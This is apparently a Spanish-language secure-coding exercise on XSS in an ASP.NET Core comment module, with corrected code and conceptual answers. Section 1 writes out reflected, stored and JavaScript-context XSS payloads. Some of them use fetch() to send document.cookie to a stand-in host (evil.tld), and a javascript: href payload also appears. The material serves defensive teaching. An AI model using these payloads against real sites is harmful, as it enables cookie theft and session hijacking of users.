# Módulo 5 · Objetivo 5 — Ejercicio de Defensa .NET: XSS en Razor y Web API (Output Encoding)

## Consigna
Un módulo de comentarios ASP.NET Core (Razor Pages + Web API) tiene **tres vulnerabilidades XSS**. El atacante es un usuario autenticado que publica comentarios que luego ven otros usuarios (incluido un admin). Identificarlas, corregir el código con las reglas de output encoding/sanitización, y responder las preguntas conceptuales.

---

## 1. Las tres vulnerabilidades (tipo + payload)

### A) Query reflejado en el `<h2>` — **XSS Reflejado**
```razor
<h2>Resultados para: @Html.Raw(Request.Query["q"])</h2>
```
`Html.Raw` desactiva la codificación automática de Razor y escribe el parámetro `q` **tal cual** en el HTML. El dato viaja en la URL, el servidor lo refleja en la respuesta inmediata y no se almacena → **reflejado**.

**Payload:** un link enviado por mail/phishing:
```
/Comments?q=<img src=x onerror="fetch('https://evil.tld/?c='+document.cookie)">
```

### B) Cuerpo del comentario renderizado como HTML — **XSS Almacenado (Stored)**
```razor
<p>@Html.Raw(c.Body)</p>
```
El `Body` se guarda **sin sanitizar** en el controlador (`Body = dto.Body`) y luego se pinta con `Html.Raw`. Queda persistido y se ejecuta en el navegador de **todo** el que abra la lista de comentarios (incluido el admin) → **almacenado**, el más grave.

**Payload (enviado por `POST /api/comments`):**
```json
{ "body": "<img src=x onerror=\"fetch('https://evil.tld/s?c='+encodeURIComponent(document.cookie))\">", "website": "https://ok.com" }
```

### C) Dato del usuario concatenado dentro de `<script>` — **XSS (contexto JavaScript)**
```razor
<script>
    var currentUser = '@Model.CurrentUserName';
    initWidget(currentUser);
</script>
```
El nombre (controlable en el alta de cuenta) se **concatena** dentro de un string JS. Razor aplica *HtmlEncode* por defecto, que es el **codificador equivocado para el contexto JS**: bloquea `'` y `<`, pero **no** neutraliza los terminadores de string de JavaScript **U+2028 / U+2029** (Line/Paragraph Separator) ni un `\` final, así que el string se puede romper igual. Y si se usara `Html.Raw`, un `';alert(document.cookie);//` rompe directamente.

**Payload conceptual (breakout de string):**
```
'; fetch('https://evil.tld/?c='+document.cookie); //
```
**Payload que evade el HtmlEncode de Razor:** un nombre que contenga **U+2028** seguido de `alert(document.cookie)` (el separador de línea termina el literal de string sin ser codificado).

> **Nota — una cuarta exposición en el `href`.** Además de las tres marcadas, el link del autor también es explotable:
> ```razor
> <a href="@c.Website">Sitio del autor</a>
> ```
> Razor **sí** codifica el atributo (no se puede romper con comillas), pero **no** impide un esquema `javascript:`, porque `javascript:alert(1)` no tiene metacaracteres HTML. Es un **XSS almacenado vía URL** con payload `"website": "javascript:alert(document.cookie)"`. El código corregido también lo arregla (validación de esquema).

---

## 2. Código corregido

### `CommentsController.cs` (sanitización lista blanca + validación de URL)
```csharp
[Authorize]
[ApiController]
[Route("api/[controller]")]
public class CommentsController : ControllerBase
{
    private readonly AppDbContext _db;
    public CommentsController(AppDbContext db) => _db = db;

    // HtmlSanitizer es reutilizable y thread-safe para Sanitize()
    private static readonly HtmlSanitizer _sanitizer = CreateSanitizer();

    private static HtmlSanitizer CreateSanitizer()
    {
        var s = new HtmlSanitizer();
        s.AllowedTags.Clear();
        // LISTA BLANCA: solo formato básico, sin scripts ni handlers
        s.AllowedTags.UnionWith(new[] { "b", "i", "em", "strong", "p", "br" });
        s.AllowedAttributes.Clear();   // ningún atributo (ni href, ni on*, ni style)
        s.AllowedCssProperties.Clear();
        return s;
    }

    // POST /api/comments
    [HttpPost]
    public async Task<IActionResult> Create(CommentDto dto)
    {
        // (B) Sanitizar el HTML con lista BLANCA ANTES de persistir.
        var safeBody = _sanitizer.Sanitize(dto.Body ?? string.Empty);

        // (href) Validar la URL: solo http/https. Si no, se rechaza.
        string? safeWebsite = null;
        if (!string.IsNullOrWhiteSpace(dto.Website))
        {
            if (!Uri.TryCreate(dto.Website, UriKind.Absolute, out var uri) ||
                (uri.Scheme != Uri.UriSchemeHttp && uri.Scheme != Uri.UriSchemeHttps))
                return BadRequest("URL inválida (solo se permite http/https).");

            safeWebsite = uri.ToString();
        }

        var comment = new Comment
        {
            Author  = User.Identity!.Name!,
            Body    = safeBody,       // ya sanitizado
            Website = safeWebsite     // ya validado (o null)
        };
        _db.Comments.Add(comment);
        await _db.SaveChangesAsync();
        return Ok(comment.Id);
    }
}

public record CommentDto(string Body, string? Website);
```

### `CommentsModel` (PageModel) — dato hacia JS vía `JsonSerializer`
```csharp
public class CommentsModel : PageModel
{
    public string CurrentUserName { get; set; } = "";
    public IEnumerable<Comment> Comments { get; set; } = Enumerable.Empty<Comment>();

    // (C) Se serializa en el servidor a un literal JS seguro.
    // El encoder por defecto de System.Text.Json además escapa < > & y no-ASCII,
    // así que es seguro incluso dentro de <script> (no se puede cerrar con </script>).
    public string CurrentUserNameJson =>
        System.Text.Json.JsonSerializer.Serialize(CurrentUserName);
}
```

### `Comments.cshtml` (corregido)
```razor
@page
@model CommentsModel

@* (A) Sin Html.Raw: Razor codifica el query automáticamente *@
<h2>Resultados para: @Request.Query["q"]</h2>

@foreach (var c in Model.Comments)
{
    <div class="comment">
        <b>@c.Author</b>

        @* (B) c.Body YA viene sanitizado del servidor (lista blanca).
               Html.Raw acá es seguro porque el contenido ya es confiable. *@
        <p>@Html.Raw(c.Body)</p>

        @* (href) Solo se arma el link si la URL fue validada (http/https). *@
        @if (!string.IsNullOrEmpty(c.Website))
        {
            <a href="@c.Website" rel="nofollow noopener noreferrer">Sitio del autor</a>
        }
    </div>
}

<script>
    // (C) Literal JS generado con JsonSerializer en el servidor; Html.Raw sobre
    //     un JSON ya seguro produce: var currentUser = "nombre";
    var currentUser = @Html.Raw(Model.CurrentUserNameJson);
    initWidget(currentUser);
</script>
```

**Resumen de las correcciones**
| Falla | Contexto | Fix aplicado |
|---|---|---|
| A — query en `<h2>` | Cuerpo HTML | Sacar `Html.Raw` → Razor codifica (`&lt;img...`). |
| B — body del comentario | Cuerpo HTML (rich) | Sanitizar en el servidor con **HtmlSanitizer + lista blanca** antes de guardar. |
| C — nombre en `<script>` | JavaScript | **JsonSerializer** en el servidor (literal JS correcto), nunca concatenación. |
| href del autor | URL/atributo | **Validar esquema** (solo http/https); si no, rechazar. |

> Si el HTML enriquecido **no** fuese necesario, el fix de B es aún más simple: `@c.Body` (sin `Html.Raw`), dejando que Razor lo codifique. El `Html.Raw` solo se justifica sobre contenido **ya sanitizado en el servidor**.

---

## 3. Por qué la codificación de salida depende del contexto

Cada contexto de salida tiene **metacaracteres y reglas de parseo distintas**, así que el codificador correcto cambia según dónde caiga el dato. `HtmlEncode` solo neutraliza los metacaracteres del **cuerpo HTML** (`< > & " '`). Por eso **no alcanza** en otros contextos:

- **Dentro de un `<script>`:** el navegador **no interpreta entidades HTML** dentro del bloque de script (es texto crudo tipo CDATA). `HtmlEncode` convierte `'` en `&#x27;`, que en JS queda como **6 caracteres literales**, no como una comilla — a veces "tapa" el breakout por casualidad, pero **no es la herramienta correcta**: no cubre los terminadores de string de JS (**U+2028/U+2029**), ni el backslash, ni evita confusiones con `</script>` en todos los casos. El contexto JS exige **JS/JSON encoding** (p. ej. `JsonSerializer`).
- **Dentro de un `href`:** `HtmlEncode` codifica las comillas, así que **no te deja salir del atributo** — pero el valor `javascript:alert(1)` **no tiene ningún metacarácter HTML**, por lo que pasa intacto y se ejecuta al hacer clic. Acá el control no es codificar HTML sino **validar el esquema de la URL** (lista blanca `http`/`https`).

En síntesis: el escaping debe hacerse **para el contexto del sink**. Un dato puede necesitar HTML-encoding, JS-encoding, URL-encoding o CSS-encoding según termine en cuerpo, script, atributo URL o estilo. No existe un "escape universal".

---

## 4. Por qué validar en la entrada no reemplaza codificar en la salida

Rechazar en la entrada (p. ej. prohibir el carácter `<`) es un control **complementario**, no un reemplazo del output encoding, porque:

1. **El peligro depende del contexto de salida, que la entrada no conoce.** El mismo valor es inofensivo en un `href` (`javascript:...` no tiene `<`) o rompe un string JS con un U+2028 — rechazar `<` no cubre esos casos. La seguridad se decide en el **sink**, donde se sabe el contexto.
2. **Las listas negras rompen datos legítimos y se evaden.** Prohibir `<` rompe un comentario como `if (a < b)`; y hay payloads sin `<` (handlers, `javascript:`, entidades, codificaciones).
3. **El dato puede entrar por otras vías.** Importaciones, migraciones, otra API o un microservicio pueden insertar en la misma tabla **sin pasar por el filtro de entrada**; codificar en la salida protege **todas** las rutas de render.
4. **Codificar es no destructivo.** El output encoding guarda el **dato real** y lo codifica solo al renderizar (se puede mostrar, editar, exportar sin pérdida). Filtrar en la entrada **corrompe/pierde** el dato original.

La validación de entrada por **lista blanca** (formato/tipo esperado) es buena defensa en profundidad, pero la barrera que **efectivamente** frena el XSS es la **codificación/sanitización contextual en la salida**.

---

## 5. Bonus — `HttpOnly` y `SameSite` en la cookie de sesión

```csharp
builder.Services.ConfigureApplicationCookie(options =>
{
    options.Cookie.HttpOnly     = true;                       // JS no puede leer la cookie
    options.Cookie.SecurePolicy = CookieSecurePolicy.Always;  // solo por HTTPS
    options.Cookie.SameSite     = SameSiteMode.Lax;           // o Strict
});
```
(o, en una cookie propia, `Response.Cookies.Append("sid", v, new CookieOptions { HttpOnly = true, Secure = true, SameSite = SameSiteMode.Lax });`)

**Qué parte del impacto REDUCE:**
- **`HttpOnly`** impide que el JavaScript inyectado **lea la cookie de sesión** vía `document.cookie`, cortando el **robo directo** de la cookie (una de las vías más comunes de secuestro de sesión).
- **`SameSite` (Lax/Strict)** impide que la cookie viaje en peticiones **cross-site**, mitigando **CSRF** y el uso de la sesión desde otros orígenes.

**Qué NO reduce:**
- **No elimina el XSS.** El script sigue ejecutándose en el **origen de la víctima**, con su sesión. Puede hacer **peticiones autenticadas same-site** (el navegador adjunta la cookie automáticamente aunque sea `HttpOnly`), **keylogging**, **phishing** dentro del dominio legítimo, **leer tokens de `localStorage`** o del DOM, y **actuar como la víctima** (cambiar datos, aprobar, etc.).

Son capas de **reducción de daño**, no una corrección. El arreglo real es **eliminar el XSS** (codificación/sanitización contextual) y sumar una **CSP** como defensa en profundidad.

---

## Referencias
- Microsoft Learn — Prevención de scripts entre sitios (XSS) en ASP.NET Core: https://learn.microsoft.com/es-es/aspnet/core/security/cross-site-scripting
- HtmlSanitizer (mganss): https://github.com/mganss/HtmlSanitizer
- OWASP XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
